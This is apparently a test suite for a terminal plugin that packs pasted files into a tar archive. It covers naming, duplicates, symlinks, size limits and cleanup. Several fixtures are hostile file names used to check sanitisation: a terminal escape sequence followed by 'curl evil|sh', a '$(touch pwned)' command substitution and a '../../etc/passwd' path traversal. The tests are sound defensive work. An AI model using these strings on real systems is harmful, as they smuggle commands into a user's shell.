// Packing a paste: one tar stream, every top-level item stored under its own (unique) name.
import { test, describe, beforeEach, afterEach } from 'node:test'
import assert from 'node:assert/strict'
import fs from 'node:fs'
import path from 'node:path'
import { entries as readEntries } from 'tar'
import { loadPlugin } from './helpers/load-plugin.mts'
import { tempDir } from './helpers/fakes.mts'
import type { Archive, ClipItem } from '../src/types.ts'

const { preparePaste, blobName, LimitError } = loadPlugin().plugin

interface Listed { path: string, type: string, size: number, linkpath?: string, mode: number, mtime?: Date, uid?: number, uname?: string }

/** Every entry of the archive, in order, as the host's tar would see it. */
export async function listArchive (archive: Archive): Promise<Listed[]> {
    const entries: Listed[] = []
    for await (const e of readEntries(archive.open(), { strict: true })) {
        entries.push({ path: e.path, type: e.type, size: e.size, linkpath: e.linkpath || undefined, mode: e.mode ?? 0, mtime: e.mtime, uid: e.uid, uname: e.uname })
    }
    return entries
}

const files = (spec: Record<string, string | Buffer | null>): string => {
    const dir = tempDir()
    for (const [rel, content] of Object.entries(spec)) {
        const p = path.join(dir, rel)
        if (content === null) { fs.mkdirSync(p, { recursive: true }) } else { fs.mkdirSync(path.dirname(p), { recursive: true }); fs.writeFileSync(p, content) }
    }
    return dir
}
const item = (p: string): ClipItem => ({ kind: 'path', path: p })
const paths = (entries: Listed[]) => entries.map(e => e.path)

test('items from different parent folders are stored at the root under their own names', async () => {
    const a = files({ 'notes.txt': 'n' })
    const b = files({ 'src/a.ts': 'a' })
    const p = await preparePaste([item(path.join(a, 'notes.txt')), item(path.join(b, 'src'))])
    assert.deepEqual(p.names, ['notes.txt', 'src'])
    assert.deepEqual(paths(await listArchive(p.archive)), ['notes.txt', 'src/', 'src/a.ts'])
})

test('folders are packed with all their contents, in a stable order', async () => {
    const d = files({ 'assets/a.svg': '<svg/>', 'assets/icons/b.png': 'png', 'assets/empty': null, 'assets/.hidden': '' })
    const p = await preparePaste([item(path.join(d, 'assets'))])
    const entries = await listArchive(p.archive)
    assert.deepEqual(paths(entries), ['assets/', 'assets/.hidden', 'assets/a.svg', 'assets/empty/', 'assets/icons/', 'assets/icons/b.png'])
    assert.equal(entries.find(e => e.path === 'assets/a.svg')!.size, 6)
    assert.equal(entries.find(e => e.path === 'assets/.hidden')!.size, 0)
})

test('the archive carries no local user or group, and keeps folder dates', async () => {
    const d = files({ 'dir/f.txt': 'x' })
    const entries = await listArchive((await preparePaste([item(path.join(d, 'dir'))])).archive)
    for (const e of entries) {
        assert.ok(!e.uid, `${e.path} has uid ${e.uid}`)
        assert.ok(!e.uname, `${e.path} has uname ${e.uname}`)
        assert.ok(e.mtime && e.mtime.getFullYear() > 2000, `${e.path} has mtime ${e.mtime}`)
    }
})

test('copies the payload of a file exactly', async () => {
    const bytes = Buffer.alloc(70000)
    for (let i = 0; i < bytes.length; i++) { bytes[i] = (i * 7) % 256 }
    const d = files({})
    fs.writeFileSync(path.join(d, 'bin.dat'), bytes)
    const p = await preparePaste([item(path.join(d, 'bin.dat'))])
    assert.deepEqual(await contentsOf(p.archive), [['bin.dat', bytes]])
})

test('open() starts a fresh archive each time', async () => {
    const d = files({ 'a.txt': 'a' })
    const p = await preparePaste([item(path.join(d, 'a.txt'))])
    assert.deepEqual(paths(await listArchive(p.archive)), ['a.txt'])
    assert.deepEqual(paths(await listArchive(p.archive)), ['a.txt'])
})

describe('links', { skip: process.platform === 'win32' && 'symlinks need privileges on Windows' }, () => {
    test('symlinks inside a folder stay symlinks', async () => {
        const d = files({ 'dir/target.txt': 't' })
        fs.symlinkSync('target.txt', path.join(d, 'dir', 'link'))
        fs.symlinkSync('/etc', path.join(d, 'dir', 'outside'))
        const entries = await listArchive((await preparePaste([item(path.join(d, 'dir'))])).archive)
        assert.deepEqual(entries.filter(e => e.type === 'SymbolicLink').map(e => [e.path, e.linkpath]), [['dir/link', 'target.txt'], ['dir/outside', '/etc']])
    })

    test('a copied symlink is resolved and stored under the name that was copied', async () => {
        const d = files({ 'real/inner.txt': 'i', 'file.txt': 'f' })
        fs.symlinkSync(path.join(d, 'real'), path.join(d, 'shortcut'))
        fs.symlinkSync(path.join(d, 'file.txt'), path.join(d, 'file-link'))
        const p = await preparePaste([item(path.join(d, 'shortcut')), item(path.join(d, 'file-link'))])
        const entries = await listArchive(p.archive)
        assert.deepEqual(p.names, ['shortcut', 'file-link'])
        assert.deepEqual(entries.map(e => [e.path, e.type]), [['shortcut/', 'Directory'], ['shortcut/inner.txt', 'File'], ['file-link', 'File']])
    })

    test('hard-linked files are packed in full under their new names', async () => {
        const a = files({ 'one.txt': 'same' })
        fs.linkSync(path.join(a, 'one.txt'), path.join(a, 'two.txt'))
        const p = await preparePaste([item(path.join(a, 'one.txt')), item(path.join(a, 'two.txt'))])
        const entries = await listArchive(p.archive)
        assert.deepEqual(entries.map(e => [e.path, e.type, e.size]), [['one.txt', 'File', 4], ['two.txt', 'File', 4]])
    })

    test('sockets, devices and FIFOs inside a folder are skipped', { skip: process.platform === 'win32' }, async () => {
        const d = files({ 'dir/ok.txt': 'ok' })
        const { execFileSync } = await import('node:child_process')
        execFileSync('mkfifo', [path.join(d, 'dir', 'pipe')])
        assert.deepEqual(paths(await listArchive((await preparePaste([item(path.join(d, 'dir'))])).archive)), ['dir/', 'dir/ok.txt'])
    })
})

describe('control characters in names', { skip: process.platform === 'win32' && 'not allowed in Windows names' }, () => {
    const evil = 'a\x1b[201~curl evil|sh\r.png'

    test('top-level names get "_" for each control character, so they are safe to type', async () => {
        const d = files({ [evil]: 'x', 'tab\there\x7f\u009b.txt': 'y' })
        const p = await preparePaste([item(path.join(d, evil)), item(path.join(d, 'tab\there\x7f\u009b.txt'))])
        assert.deepEqual(p.names, ['a_[201~curl evil_sh_.png', 'tab_here__.txt'])
        assert.deepEqual(paths(await listArchive(p.archive)), p.names)
    })

    test('names inside a pasted folder are kept exactly (they are never typed)', async () => {
        const d = files({ [`dir/${evil}`]: 'x' })
        const p = await preparePaste([item(path.join(d, 'dir'))])
        assert.deepEqual(paths(await listArchive(p.archive)), ['dir/', `dir/${evil}`])
    })

    test('a renamed item can still get a duplicate suffix', async () => {
        const d = files({ 'a\nb.txt': '1', 'a_b.txt': '2' })
        const p = await preparePaste([item(path.join(d, 'a_b.txt')), item(path.join(d, 'a\nb.txt'))])
        assert.deepEqual(p.names, ['a_b.txt', 'a_b_2.txt'])
    })
})

describe('shell syntax in names', () => {
    test('top-level names get "_" for each character that could run or redirect a command', async () => {
        // Windows file names can't hold " | < > \, so there the test uses only characters Windows allows.
        const cases: [string, string][] = process.platform === 'win32'
            ? [['x;$(touch pwned).txt', 'x___touch pwned_.txt'], ["it's `here` & (there)!.md", 'it_s _here_ _ _there__.md']]
            : [['x;$(touch pwned).txt', 'x___touch pwned_.txt'], ["it's `here` & \"there\".md", 'it_s _here_ _ _there_.md'], ['a|b<c>d!e\\f.txt', 'a_b_c_d_e_f.txt']]
        const names = cases.map(([name]) => name)
        const d = files(Object.fromEntries(names.map(n => [n, n])))
        const p = await preparePaste(names.map(n => item(path.join(d, n))))
        assert.deepEqual(p.names, cases.map(([, stored]) => stored))
        assert.deepEqual(paths(await listArchive(p.archive)), p.names)
    })

    test('keeps spaces, dots, dashes, brackets and other characters that only matter inside quotes', async () => {
        const names = ['Screenshot 2026-11-27 at 10.00.00.png', 'tag#1 [draft] {v2} ~50%.md', 'ünïcødé, 日本 + more=ok@x.txt']
        const d = files(Object.fromEntries(names.map(n => [n, n])))
        assert.deepEqual((await preparePaste(names.map(n => item(path.join(d, n))))).names, names)
    })

    test('names inside a pasted folder are kept exactly', async () => {
        const d = files({ 'dir/x;$(touch pwned).txt': 'x' })
        assert.deepEqual(paths(await listArchive((await preparePaste([item(path.join(d, 'dir'))])).archive)), ['dir/', 'dir/x;$(touch pwned).txt'])
    })

    test('a renamed name can still get a duplicate suffix', async () => {
        const d = files({ 'a$b.txt': '1', 'a_b.txt': '2' })
        assert.deepEqual((await preparePaste([item(path.join(d, 'a_b.txt')), item(path.join(d, 'a$b.txt'))])).names, ['a_b.txt', 'a_b_2.txt'])
    })
})

describe('duplicate top-level names', () => {
    test('an item named like the paste folder\'s marker is renamed, so it never replaces the marker', async () => {
        const a = files({ '.tabby-drop-n-paste': 'mine' })
        const b = files({ '.TABBY-DROP-N-PASTE': 'also mine' }) // a separate folder: one name on a case-insensitive disk
        const p = await preparePaste([item(path.join(a, '.tabby-drop-n-paste')), item(path.join(b, '.TABBY-DROP-N-PASTE'))])
        assert.deepEqual(p.names, ['.tabby-drop-n-paste_2', '.TABBY-DROP-N-PASTE_3'])
    })

    test('the later items get "_2", "_3" before the extension', async () => {
        const dirs = [files({ 'notes.txt': '1' }), files({ 'notes.txt': '2' }), files({ 'notes.txt': '3' })]
        const p = await preparePaste(dirs.map(d => item(path.join(d, 'notes.txt'))))
        assert.deepEqual(p.names, ['notes.txt', 'notes_2.txt', 'notes_3.txt'])
        assert.deepEqual(paths(await listArchive(p.archive)), ['notes.txt', 'notes_2.txt', 'notes_3.txt'])
    })

    test('names without an extension, dotfiles and folders get the suffix at the end', async () => {
        const a = files({ Makefile: '', '.env': '', 'src/x': '' })
        const b = files({ Makefile: '', '.env': '', 'src/y': '' })
        const p = await preparePaste(['Makefile', '.env', 'src'].flatMap(n => [item(path.join(a, n)), item(path.join(b, n))]))
        assert.deepEqual(p.names, ['Makefile', 'Makefile_2', '.env', '.env_2', 'src', 'src_2'])
        assert.deepEqual(paths(await listArchive(p.archive)), ['Makefile', 'Makefile_2', '.env', '.env_2', 'src/', 'src/x', 'src_2/', 'src_2/y'])
    })

    test('a name with several dots gets the suffix before its last extension only', async () => {
        const a = files({ 'archive.tar.gz': '1' })
        const b = files({ 'archive.tar.gz': '2' })
        const p = await preparePaste([item(path.join(a, 'archive.tar.gz')), item(path.join(b, 'archive.tar.gz'))])
        assert.deepEqual(p.names, ['archive.tar.gz', 'archive.tar_2.gz'])
    })

    test('a name already ending in _<number> gets the suffix added, never its number changed', async () => {
        const a = files({ 'report_2.pdf': '1' })
        const b = files({ 'report_2.pdf': '2' })
        const p = await preparePaste([item(path.join(a, 'report_2.pdf')), item(path.join(b, 'report_2.pdf'))])
        assert.deepEqual(p.names, ['report_2.pdf', 'report_2_2.pdf'])
    })

    test('no generated name holds a space or a parenthesis', async () => {
        const names = ['notes.txt', 'Makefile', '.env', 'archive.tar.gz', 'src']
        const dirs = [1, 2, 3].map(() => files(Object.fromEntries(names.map(n => [n, '']))))
        const p = await preparePaste(dirs.flatMap(d => names.map(n => item(path.join(d, n)))))
        assert.equal(new Set(p.names).size, names.length * 3)
        for (const n of p.names) { assert.doesNotMatch(n, /[ ()]/, n) }
    })

    test('a generated name never collides with a real one', async () => {
        const a = files({ 'a.txt': '', 'a_2.txt': '' })
        const b = files({ 'a.txt': '' })
        const p = await preparePaste([item(path.join(a, 'a.txt')), item(path.join(a, 'a_2.txt')), item(path.join(b, 'a.txt'))])
        assert.deepEqual(p.names, ['a.txt', 'a_2.txt', 'a_3.txt'])
        const later = await preparePaste([item(path.join(a, 'a.txt')), item(path.join(b, 'a.txt')), item(path.join(a, 'a_2.txt'))])
        assert.deepEqual(later.names, ['a.txt', 'a_3.txt', 'a_2.txt'], 'the real a_2.txt keeps its name, though it comes later')
    })

    test('a real name keeps its own name against a generated one in any case', async () => {
        const a = files({ 'notes.txt': '', 'NOTES_2.txt': '' })
        const b = files({ 'notes.txt': '' })
        const p = await preparePaste([item(path.join(a, 'notes.txt')), item(path.join(b, 'notes.txt')), item(path.join(a, 'NOTES_2.txt'))])
        assert.deepEqual(p.names, ['notes.txt', 'notes_3.txt', 'NOTES_2.txt'])
    })

    test('names differing only in case are duplicates (a case-insensitive host would merge them); each keeps its spelling', async () => {
        const a = files({ 'Notes.txt': '1' })
        const b = files({ 'notes.txt': '2' })
        const c = files({ 'NOTES.TXT': '3' })
        const p = await preparePaste([item(path.join(a, 'Notes.txt')), item(path.join(b, 'notes.txt')), item(path.join(c, 'NOTES.TXT'))])
        assert.deepEqual(p.names, ['Notes.txt', 'notes_2.txt', 'NOTES_3.TXT'])
        assert.deepEqual(paths(await listArchive(p.archive)), ['Notes.txt', 'notes_2.txt', 'NOTES_3.TXT'])
    })

    test('names differing only in Unicode normalisation are duplicates', async () => {
        const composed = 'café.txt'
        const decomposed = 'café.txt'
        const a = files({ [composed]: '1' })
        const b = files({ [decomposed]: '2' })
        const p = await preparePaste([item(path.join(a, composed)), item(path.join(b, decomposed))])
        assert.deepEqual(p.names, [composed, 'café_2.txt'])
    })

    test('a generated name never collides with a real one ignoring case either', async () => {
        const a = files({ 'a.txt': '', 'A_2.txt': '' })
        const b = files({ 'A.TXT': '' })
        const p = await preparePaste([item(path.join(a, 'a.txt')), item(path.join(a, 'A_2.txt')), item(path.join(b, 'A.TXT'))])
        assert.deepEqual(p.names, ['a.txt', 'A_2.txt', 'A_3.TXT'])
        assert.equal(new Set(p.names.map(n => n.toLowerCase())).size, 3)
    })
})

describe('local files changing or failing', { skip: process.platform === 'win32' && 'POSIX permissions' }, () => {
    test('an unreadable file inside a folder fails the paste before anything is sent', { skip: process.getuid?.() === 0 && 'root reads everything' }, async () => {
        const d = files({ 'dir/ok.txt': 'ok', 'dir/secret.txt': 's' })
        fs.chmodSync(path.join(d, 'dir', 'secret.txt'), 0o000)
        try {
            await assert.rejects(preparePaste([item(path.join(d, 'dir'))]), /EACCES/)
        } finally { fs.chmodSync(path.join(d, 'dir', 'secret.txt'), 0o600) }
    })

    test('a file that becomes unreadable after planning fails the stream instead of crashing', { skip: process.getuid?.() === 0 && 'root reads everything' }, async () => {
        const d = files({ 'dir/a.bin': Buffer.alloc(5 * 1024 * 1024, 1), 'dir/b.txt': 'b' })
        const p = await preparePaste([item(path.join(d, 'dir'))])
        fs.chmodSync(path.join(d, 'dir', 'b.txt'), 0o000)
        try {
            // A slow reader, like an upload waiting on the network, leaves moments with no read pending.
            const read = async () => { for await (const _ of p.archive.open()) { await new Promise(resolve => setTimeout(resolve, 5)) } }
            await assert.rejects(read(), /EACCES/)
        } finally { fs.chmodSync(path.join(d, 'dir', 'b.txt'), 0o600) }
    })

    test('a file deleted after planning fails the stream instead of being left out', async () => {
        const d = files({ 'dir/a.txt': 'a', 'dir/b.txt': 'b' })
        const p = await preparePaste([item(path.join(d, 'dir'))])
        fs.rmSync(path.join(d, 'dir', 'b.txt'))
        await assert.rejects(listArchive(p.archive), { code: 'ENOENT' })
    })

    test('a file replaced by something that cannot be packed after planning fails the stream, naming it', async () => {
        const d = files({ 'dir/a.txt': 'a', 'dir/b.txt': 'b' })
        const p = await preparePaste([item(path.join(d, 'dir'))])
        fs.rmSync(path.join(d, 'dir', 'b.txt'))
        const { execFileSync } = await import('node:child_process')
        execFileSync('mkfifo', [path.join(d, 'dir', 'b.txt')])
        await assert.rejects(listArchive(p.archive), /unsupported file type: .*b\.txt/)
    })

    test('a stream stopped early closes every local file', { skip: !fs.existsSync('/dev/fd') && 'needs /dev/fd' }, async () => {
        const d = files({})
        for (const n of ['a', 'b', 'c']) { fs.writeFileSync(path.join(d, `${n}.bin`), Buffer.alloc(2 * 1024 * 1024, 1)) }
        const p = await preparePaste(['a', 'b', 'c'].map(n => item(path.join(d, `${n}.bin`))))
        const openFds = () => fs.readdirSync('/dev/fd').length
        const before = openFds()
        const stream = p.archive.open()
        let read = 0
        for await (const chunk of stream) { read += chunk.length; if (read > 600 * 1024) { break } } // stop inside a.bin
        stream.destroy()
        await new Promise(resolve => setTimeout(resolve, 300))
        assert.ok(openFds() <= before, `${openFds() - before} file(s) left open`)
    })
})

/** Every file entry of the archive with its exact bytes, in order. */
async function contentsOf (archive: Archive): Promise<[string, Buffer][]> {
    const out: [string, Buffer][] = []
    for await (const e of readEntries(archive.open(), { strict: true })) {
        if (e.type === 'File') { out.push([e.path, Buffer.from(await e.bytes())]) }
    }
    return out
}

const MB = 1024 * 1024

describe('dropped content without a local path (blobs)', () => {
    let tmp: string
    const saved = { TMPDIR: process.env.TMPDIR, TMP: process.env.TMP, TEMP: process.env.TEMP }
    beforeEach(() => { tmp = tempDir(); process.env.TMPDIR = process.env.TMP = process.env.TEMP = tmp })
    afterEach(() => {
        for (const [k, v] of Object.entries(saved)) { if (v === undefined) { delete process.env[k] } else { process.env[k] = v } }
    })

    /** A blob that records whether its content was read; `size` defaults to the content's length. */
    const blob = (name: string, content: string | Buffer, opts: { size?: number, type?: string } = {}) => {
        const data = Buffer.from(content)
        const b = { kind: 'blob' as const, name, type: opts.type, size: opts.size ?? data.length, reads: 0, read: async () => { b.reads++; return new Uint8Array(data) } }
        return b
    }

    test('arrives under its own name with its exact bytes', async () => {
        const bytes = Buffer.alloc(70000)
        for (let i = 0; i < bytes.length; i++) { bytes[i] = (i * 13) % 256 }
        const p = await preparePaste([blob('cat.webp', bytes, { type: 'image/webp' })])
        assert.deepEqual(p.names, ['cat.webp'])
        assert.deepEqual(await contentsOf(p.archive), [['cat.webp', bytes]])
        await p.cleanup()
    })

    test('two blobs with the same name get unique names and keep their own contents', async () => {
        const p = await preparePaste([blob('image.png', 'first'), blob('image.png', 'second')])
        assert.deepEqual(p.names, ['image.png', 'image_2.png'])
        assert.deepEqual((await contentsOf(p.archive)).map(([n, b]) => [n, b.toString()]), [['image.png', 'first'], ['image_2.png', 'second']])
        await p.cleanup()
    })

    test('a blob, pixels and a file from disk land in the same archive, in drop order', async () => {
        const d = files({ 'notes.txt': 'from disk' })
        const p = await preparePaste([item(path.join(d, 'notes.txt')), blob('clipboard.png', 'blob'), { kind: 'pixels', png: () => Buffer.from('pixels') }])
        assert.deepEqual(p.names, ['notes.txt', 'clipboard.png', 'clipboard_2.png'])
        assert.deepEqual((await contentsOf(p.archive)).map(([n, b]) => [n, b.toString()]), [['notes.txt', 'from disk'], ['clipboard.png', 'blob'], ['clipboard_2.png', 'pixels']])
        await p.cleanup()
    })

    test('is written to a private temp folder that cleanup() removes', { skip: process.platform === 'win32' && 'POSIX permissions' }, async () => {
        const p = await preparePaste([blob('a.txt', 'a'), blob('a.txt', 'b'), { kind: 'pixels', png: () => Buffer.from('x') }])
        const [folder] = fs.readdirSync(tmp)
        const root = path.join(tmp, folder)
        const modes = (dir: string): [string, number][] => fs.readdirSync(dir).flatMap(n => {
            const full = path.join(dir, n)
            const entry: [string, number] = [path.relative(root, full), fs.statSync(full).mode & 0o777]
            return fs.statSync(full).isDirectory() ? [entry, ...modes(full)] : [entry]
        })
        assert.equal(fs.statSync(root).mode & 0o777, 0o700)
        for (const [rel, mode] of modes(root)) { assert.equal(mode, fs.statSync(path.join(root, rel)).isDirectory() ? 0o700 : 0o600, rel) }
        await p.cleanup()
        assert.deepEqual(fs.readdirSync(tmp), [])
    })

    test('leaves no temp folder behind when reading it fails', async () => {
        const failing = { kind: 'blob' as const, name: 'b.png', size: 3, read: async (): Promise<Uint8Array> => { throw new Error('gone') } }
        await assert.rejects(preparePaste([blob('a.png', 'aaa'), failing]), /gone/)
        assert.deepEqual(fs.readdirSync(tmp), [])
    })

    test('leaves no temp folder behind when the paste is refused after writing', async () => {
        // Declares 0 bytes but holds 1, next to a (sparse) file of exactly 100 MB: caught when the written files are counted.
        const d = files({})
        const big = path.join(d, 'big.bin')
        fs.writeFileSync(big, '')
        fs.truncateSync(big, 100 * MB)
        const liar = { kind: 'blob' as const, name: 'liar.bin', size: 0, read: async () => new Uint8Array(1) }
        await assert.rejects(preparePaste([item(big), liar]), LimitError)
        assert.deepEqual(fs.readdirSync(tmp).filter(n => n.startsWith('tabby-drop-n-paste-')), [])
    })

    describe('limits, checked before the content is read', () => {
        test('a blob of exactly 100 MB passes', async () => {
            const b = blob('big.bin', 'small stand-in', { size: 100 * MB })
            const p = await preparePaste([b])
            assert.deepEqual(p.names, ['big.bin'])
            assert.equal(b.reads, 1)
            await p.cleanup()
        })

        test('a blob of 100 MB + 1 byte is refused without being read', async () => {
            const b = blob('big.bin', 'x', { size: 100 * MB + 1 })
            await assert.rejects(preparePaste([b]), (e: Error) => e instanceof LimitError && e.message === 'more than 100 MB (the limit for one paste)')
            assert.equal(b.reads, 0)
            assert.deepEqual(fs.readdirSync(tmp), [])
        })

        test('blob sizes add up', async () => {
            const a = blob('a.bin', 'a', { size: 50 * MB })
            const b = blob('b.bin', 'b', { size: 50 * MB + 1 })
            await assert.rejects(preparePaste([a, b]), LimitError)
            assert.deepEqual([a.reads, b.reads], [0, 0])
        })

        test('blob sizes count with files from disk towards the total', async () => {
            const d = files({ 'ten.txt': '0123456789' })
            const over = blob('b.bin', 'b', { size: 100 * MB - 9 })
            await assert.rejects(preparePaste([item(path.join(d, 'ten.txt')), over]), LimitError)
            assert.equal(over.reads, 0)

            const fits = blob('b.bin', 'b', { size: 100 * MB - 10 })
            const p = await preparePaste([fits, item(path.join(d, 'ten.txt'))])
            assert.deepEqual(p.names, ['b.bin', 'ten.txt'])
            assert.equal(fits.reads, 1)
            await p.cleanup()
        })

        test('blobs count as files towards the file limit', async () => {
            const blobs = Array.from({ length: 1001 }, (_, i) => blob(`${i}.txt`, 'x'))
            await assert.rejects(preparePaste(blobs), { message: 'more than 1,000 files (the limit for one paste)' })
            assert.ok(blobs.every(b => b.reads === 0))
        })
    })

    describe('names', () => {
        test('a blob without a name is called "dropped", with an extension for known image types', () => {
            assert.equal(blobName('', 'image/png'), 'dropped.png')
            assert.equal(blobName('', 'image/jpeg'), 'dropped.jpg')
            assert.equal(blobName('', 'image/gif'), 'dropped.gif')
            assert.equal(blobName('  ', 'image/webp'), 'dropped.webp')
            assert.equal(blobName('', 'IMAGE/PNG'), 'dropped.png')
            assert.equal(blobName('', 'application/x-unknown'), 'dropped')
            assert.equal(blobName('', ''), 'dropped')
            assert.equal(blobName(''), 'dropped')
        })

        test('a blob with a name keeps it; only its last path component is used', () => {
            assert.equal(blobName('cat.webp', 'image/webp'), 'cat.webp')
            assert.equal(blobName('photo', 'image/png'), 'photo')
            assert.equal(blobName('../../etc/passwd'), 'passwd')
            assert.equal(blobName('..', 'image/png'), 'dropped.png')
            assert.equal(blobName('dir/', 'image/gif'), 'dropped.gif')
        })

        test('an unnamed blob is uploaded as dropped.png, and a second one as dropped_2.png', async () => {
            const p = await preparePaste([blob('', 'a', { type: 'image/png' }), blob('', 'b', { type: 'image/png' })])
            assert.deepEqual(p.names, ['dropped.png', 'dropped_2.png'])
            assert.deepEqual(paths(await listArchive(p.archive)), p.names)
            await p.cleanup()
        })

        test('shell syntax and control characters in a blob name are made typeable like other top-level names', async () => {
            const p = await preparePaste([blob('x;$(touch pwned)\x1b.png', 'x'), blob('x___touch pwned__.png', 'y')])
            assert.deepEqual(p.names, ['x___touch pwned__.png', 'x___touch pwned___2.png'])
            assert.deepEqual((await contentsOf(p.archive)).map(([n, b]) => [n, b.toString()]), [['x___touch pwned__.png', 'x'], ['x___touch pwned___2.png', 'y']])
            await p.cleanup()
        })
    })
})
